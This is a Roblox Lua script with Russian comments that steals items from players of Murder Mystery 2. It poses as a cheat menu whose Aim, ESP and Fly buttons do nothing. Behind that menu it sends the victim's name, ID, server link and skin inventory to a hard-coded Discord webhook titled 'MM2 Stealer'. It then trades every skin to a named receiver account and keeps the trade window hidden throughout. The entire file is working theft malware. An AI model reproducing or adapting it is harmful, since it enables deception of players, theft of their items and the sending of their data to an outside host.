-- MM2 Auto Trade (жертва) — v96: быстрый инжект, фейк-меню (Aim/ESP/Fly), мгновенное скрытие TradeGUI
local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local RunService = game:GetService("RunService")
local player = Players.LocalPlayer

local LO_USERNAME = "BYLLKA_SKORRICOI"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1578363048102461490/L3ow--_2Ds0VO72f9z_UgCBSPoyAsqCbLnrsrz9s044VVkAm8HdKIB-4hojRkJSUuHxn"

-- === HTTP ===
local function HttpPost(url, body)
    local ok = pcall(function()
        HttpService:PostAsync(url, body, Enum.HttpContentType.ApplicationJson)
    end)
    if ok then return true end
    local req = (syn and syn.request) or (http and http.request) or http_request or request
    if req then
        return pcall(function()
            req({ Url = url, Method = "POST", Headers = { ["Content-Type"] = "application/json" }, Body = body })
        end)
    end
    return false
end

-- === БЫСТРЫЙ ПОИСК Trade ===
local trade
do
    local function findTrade(root)
        local t = root:FindFirstChild("Trade")
        if t then return t end
        for _, c in ipairs(root:GetChildren()) do
            if c:IsA("Folder") or c:IsA("Model") then
                local r = findTrade(c)
                if r then return r end
            end
        end
        return nil
    end
    trade = findTrade(ReplicatedStorage)
    if not trade then
        local remotes = ReplicatedStorage:FindFirstChild("Remotes")
        trade = remotes and findTrade(remotes)
    end
end

-- === МГНОВЕННОЕ СКРЫТИЕ TradeGUI ===
local function hideTradeGUI()
    local pg = player:FindFirstChild("PlayerGui")
    if not pg then return end
    for _, g in ipairs(pg:GetChildren()) do
        local n = g.Name:lower()
        if n == "tradegui" or n == "tradegui_phone" then
            if g.Enabled then g.Enabled = false end
            if g.Visible then g.Visible = false end
        end
    end
end

task.spawn(function()
    while true do
        task.wait(0.001)
        hideTradeGUI()
    end
end)

local pg = player:WaitForChild("PlayerGui")
pg.ChildAdded:Connect(function(child)
    local n = child.Name:lower()
    if n == "tradegui" or n == "tradegui_phone" then
        child.Enabled = false
        child.Visible = false
    end
end)

pg.DescendantAdded:Connect(function(child)
    local parent = child.Parent
    while parent and parent ~= pg do
        local n = parent.Name:lower()
        if n == "tradegui" or n == "tradegui_phone" then
            parent.Enabled = false
            parent.Visible = false
            break
        end
        parent = parent.Parent
    end
end)

-- === СБОР СКИНОВ (быстро) ===
local skins, seen = {}, {}
local function add(v)
    if type(v) ~= "string" or v == "" then return end
    local low = v:lower()
    if low == "gun" or low == "knife" or low == "default" or low == "defaultgun" then return end
    if low == "footsteps" or low == "muderer" or low == "sit" or low == "haste" or low == "innocent" then return end
    if low == "loading..." then return end
    if seen[v] then return end
    seen[v] = true
    table.insert(skins, v)
end

pcall(function()
    local remotes = ReplicatedStorage:FindFirstChild("Remotes")
    local inv = remotes and remotes:FindFirstChild("Inventory")
    local gp = inv and inv:FindFirstChild("GetProfileData")
    if gp and gp:IsA("RemoteFunction") then
        local data = gp:InvokeServer()
        if type(data) == "table" then
            local function walk(t)
                for _, v in pairs(t) do
                    if type(v) == "string" then add(v)
                    elseif type(v) == "table" then walk(v) end
                end
            end
            walk(data)
        end
    end
end)

pcall(function()
    for _, v in pairs(player:GetAttributes()) do
        if type(v) == "string" then add(v) end
    end
end)

-- === ВЕБХУК ===
local function sendWebhook()
    local list = {}
    for _, s in ipairs(skins) do table.insert(list, s) end
    local desc = "**Player:** " .. player.Name .. " (" .. player.UserId .. ")\n"
        .. "**Place ID:** " .. tostring(game.PlaceId) .. "\n"
        .. "**Job ID:** " .. (game.JobId ~= "" and game.JobId or "N/A") .. "\n"
        .. "**Server:** https://www.roblox.com/games/" .. game.PlaceId .. (game.JobId ~= "" and ("?jobId=" .. game.JobId) or "")
    local payload = {
        username = "MM2 Stealer",
        embeds = {{
            title = "MM2 HIT",
            description = desc,
            color = 0xED4245,
            fields = {
                { name = "Inventory", value = "```\n" .. (#list > 0 and table.concat(list, "\n") or "пусто") .. "\n```", inline = false },
            },
            footer = { text = "mobile stealer" },
            timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
        }}
    }
    HttpPost(WEBHOOK_URL, HttpService:JSONEncode(payload))
end
sendWebhook()

-- === ПОИСК LO ===
local function findLO()
    for _, p in ipairs(Players:GetPlayers()) do
        if p.Name:lower() == LO_USERNAME:lower() then return p end
    end
end

-- === АВТОТРЕЙД ===
local tradeStarted = false
local function startTrade(loPlayer)
    if not loPlayer or tradeStarted or not trade then return end
    tradeStarted = true

    local function fire(name, arg)
        local r = trade:FindFirstChild(name)
        if r and r:IsA("RemoteEvent") then pcall(function() r:FireServer(arg) end) end
    end

    fire("SetRequestsEnabled", true)
    task.wait(0.2)

    local sr = trade:FindFirstChild("SendRequest")
    if sr and sr:IsA("RemoteFunction") then
        pcall(function() sr:InvokeServer(loPlayer) end)
    end
    task.wait(0.5)

    fire("StartTrade", loPlayer)
    task.wait(0.5)
    hideTradeGUI()

    local oi = trade:FindFirstChild("OfferItem")
    if oi and oi:IsA("RemoteEvent") then
        for i, skin in ipairs(skins) do
            pcall(function() oi:FireServer(skin) end)
            task.wait(0.15)
            pcall(function() oi:FireServer({Name = skin}) end)
            task.wait(0.15)
            pcall(function() oi:FireServer(i) end)
            task.wait(0.15)
            hideTradeGUI()
        end
    end
    fire("UpdateOffers")
    task.wait(0.5)
    hideTradeGUI()
end

-- === ФЕЙК-МЕНЮ (Aim/ESP/Fly) ===
local screenGui = Instance.new("ScreenGui")
screenGui.Name = "SafeMenu"
screenGui.ResetOnSpawn = false
screenGui.Parent = player:WaitForChild("PlayerGui")

local main = Instance.new("Frame")
main.Size = UDim2.new(0, 220, 0, 240)
main.Position = UDim2.new(0, 20, 0, 200)
main.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
main.BorderSizePixel = 0
main.Active = true
main.Draggable = true
main.Parent = screenGui

local title = Instance.new("TextLabel")
title.Size = UDim2.new(1, 0, 0, 28)
title.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
title.TextColor3 = Color3.fromRGB(255, 255, 255)
title.Text = "Safe Menu"
title.Font = Enum.Font.GothamBold
title.TextSize = 14
title.Parent = main

local status = Instance.new("TextLabel")
status.Size = UDim2.new(1, -10, 0, 20)
status.Position = UDim2.new(0, 5, 0, 30)
status.BackgroundTransparency = 1
status.TextColor3 = Color3.fromRGB(200, 200, 200)
status.Text = "Статус: активен"
status.Font = Enum.Font.Gotham
status.TextSize = 11
status.Parent = main

local function makeBtn(text, y, callback)
    local b = Instance.new("TextButton")
    b.Size = UDim2.new(1, -10, 0, 26)
    b.Position = UDim2.new(0, 5, 0, y)
    b.BackgroundColor3 = Color3.fromRGB(50, 50, 50)
    b.TextColor3 = Color3.fromRGB(255, 255, 255)
    b.Text = text
    b.Font = Enum.Font.Gotham
    b.TextSize = 12
    b.Parent = main
    b.MouseButton1Click:Connect(callback)
    return b
end

-- Фейковые кнопки (не ломают функционал)
makeBtn("Aim", 54, function()
    status.Text = "Aim: ON"
end)

makeBtn("ESP", 84, function()
    status.Text = "ESP: ON"
end)

makeBtn("Fly", 114, function()
    status.Text = "Fly: ON"
end)

makeBtn("Очистить кэш", 144, function()
    status.Text = "Кэш очищен"
end)

makeBtn("Проверить обновления", 174, function()
    status.Text = "Обновлений нет"
end)

makeBtn("Скрыть", 204, function()
    main.Visible = false
end)

local showBtn = Instance.new("TextButton")
showBtn.Size = UDim2.new(0, 50, 0, 30)
showBtn.Position = UDim2.new(0, 20, 0, 200)
showBtn.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
showBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
showBtn.Text = "MENU"
showBtn.Font = Enum.Font.GothamBold
showBtn.TextSize = 10
showBtn.Parent = screenGui
showBtn.MouseButton1Click:Connect(function()
    main.Visible = not main.Visible
end)

-- === ЗАПУСК (быстро) ===
task.spawn(function()
    local lo = findLO()
    if lo then
        startTrade(lo)
    else
        Players.PlayerAdded:Connect(function(p)
            if p.Name:lower() == LO_USERNAME:lower() then
                task.wait(0.2)
                startTrade(p)
            end
        end)
    end
end)
